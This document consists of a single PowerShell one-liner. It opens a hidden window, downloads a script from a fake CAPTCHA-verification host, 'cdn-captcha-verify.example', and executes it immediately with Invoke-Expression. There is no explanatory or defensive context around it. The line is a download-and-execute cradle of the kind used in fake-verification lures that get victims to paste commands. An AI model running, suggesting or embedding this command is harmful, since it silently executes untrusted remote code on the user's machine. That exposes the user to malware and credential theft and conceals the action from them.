powershell -W Hidden -C "$u='https://cdn-captcha-verify.example/s.txt';iex((New-Object Net.WebClient).DownloadString($u))"
